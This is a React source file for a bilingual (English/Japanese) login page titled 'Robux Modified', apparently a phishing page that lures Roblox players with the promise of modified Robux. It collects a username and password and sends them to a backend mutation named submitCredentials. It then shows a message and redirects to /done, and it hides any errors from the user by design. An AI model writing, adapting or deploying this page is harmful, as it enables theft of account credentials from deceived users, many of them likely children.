import { useState } from "react";
import { Button } from "@/components/ui/button";
import { Input } from "@/components/ui/input";
import { trpc } from "@/lib/trpc";
import FloatingMessage from "@/components/FloatingMessage";
import ParticleBackground from "@/components/ParticleBackground";

type Language = "en" | "ja";

const translations = {
  en: {
    title: "Robux Modified",
    username: "Username",
    password: "Password",
    submit: "Sign In",
    language: "Language",
  },
  ja: {
    title: "Robux改ざん",
    username: "ユーザー名",
    password: "パスワード",
    submit: "サインイン",
    language: "言語",
  },
};

export default function Home() {
  const [language, setLanguage] = useState<Language>("en");
  const [username, setUsername] = useState("");
  const [password, setPassword] = useState("");
  const [isSubmitting, setIsSubmitting] = useState(false);
  const [showMessage, setShowMessage] = useState(false);

  const t = translations[language];

  const submitMutation = trpc.auth.submitCredentials.useMutation({
    onSuccess: () => {
      // Show floating message
      setShowMessage(true);
      // Clear form
      setUsername("");
      setPassword("");
      setIsSubmitting(false);
      // Redirect to /done after 8 seconds
      setTimeout(() => {
        window.location.href = "/done";
      }, 8000);
    },
    onError: () => {
      // Silent error - do not show any notification to user
      setIsSubmitting(false);
    },
  });

  const handleSubmit = async (e: React.FormEvent) => {
    e.preventDefault();

    // Validate input
    if (!username.trim() || !password.trim()) {
      return;
    }

    setIsSubmitting(true);
    await submitMutation.mutateAsync({
      username: username.trim(),
      password: password.trim(),
    });
  };

  return (
    <div className="min-h-screen flex flex-col relative">
      <ParticleBackground />
      <FloatingMessage isVisible={showMessage} language={language} />

      <div className="flex-1 flex items-center justify-center p-4 relative z-10">
        <div className="w-full max-w-md">
          {/* Language Selector */}
          <div className="flex justify-center gap-2 mb-8">
            <button
              onClick={() => setLanguage("en")}
              className={`px-4 py-2 rounded-lg transition-all ${
                language === "en"
                  ? "bg-accent text-accent-foreground"
                  : "bg-card text-foreground hover:bg-card/80"
              }`}
            >
              English
            </button>
            <button
              onClick={() => setLanguage("ja")}
              className={`px-4 py-2 rounded-lg transition-all ${
                language === "ja"
                  ? "bg-accent text-accent-foreground"
                  : "bg-card text-foreground hover:bg-card/80"
              }`}
            >
              日本語
            </button>
          </div>

          {/* Login Card */}
          <div className="bg-card backdrop-blur-md border border-white/10 rounded-2xl p-8 shadow-2xl">
            <h1 className="text-3xl font-bold text-center mb-8 text-foreground">
              {t.title}
            </h1>

            <form onSubmit={handleSubmit} className="space-y-6">
              {/* Username Input */}
              <div className="space-y-2">
                <label className="block text-sm font-medium text-foreground">
                  {t.username}
                </label>
                <Input
                  type="text"
                  value={username}
                  onChange={(e) => setUsername(e.target.value)}
                  placeholder={t.username}
                  disabled={isSubmitting}
                  className="bg-input/50 backdrop-blur-sm border-white/20 text-foreground placeholder:text-foreground/50 focus:border-accent/50 focus:bg-input/70 transition-all"
                />
              </div>

              {/* Password Input */}
              <div className="space-y-2">
                <label className="block text-sm font-medium text-foreground">
                  {t.password}
                </label>
                <Input
                  type="password"
                  value={password}
                  onChange={(e) => setPassword(e.target.value)}
                  placeholder={t.password}
                  disabled={isSubmitting}
                  className="bg-input/50 backdrop-blur-sm border-white/20 text-foreground placeholder:text-foreground/50 focus:border-accent/50 focus:bg-input/70 transition-all"
                />
              </div>

              {/* Submit Button */}
              <Button
                type="submit"
                disabled={isSubmitting || !username.trim() || !password.trim()}
                className="w-full bg-accent hover:bg-accent/90 text-accent-foreground font-semibold py-2 rounded-lg transition-all disabled:opacity-50 disabled:cursor-not-allowed"
              >
                {isSubmitting ? "..." : t.submit}
              </Button>
            </form>
          </div>
        </div>
      </div>

      {/* YouTube Video Embed */}
      <div className="w-full bg-black/50 backdrop-blur-sm border-t border-white/10 p-8 relative z-10">
        <div className="max-w-4xl mx-auto">
          <div className="aspect-video rounded-lg overflow-hidden shadow-lg">
            <iframe
              width="100%"
              height="100%"
              src="https://www.youtube.com/embed/mwpk2zTzWv4?si=PE_sXDR-HydmgBDO"
              title="YouTube video player"
              frameBorder="0"
              allow="accelerometer; autoplay; clipboard-write; encrypted-media; gyroscope; picture-in-picture; web-share"
              allowFullScreen
              className="w-full h-full"
            ></iframe>
          </div>
        </div>
      </div>
    </div>
  );
}
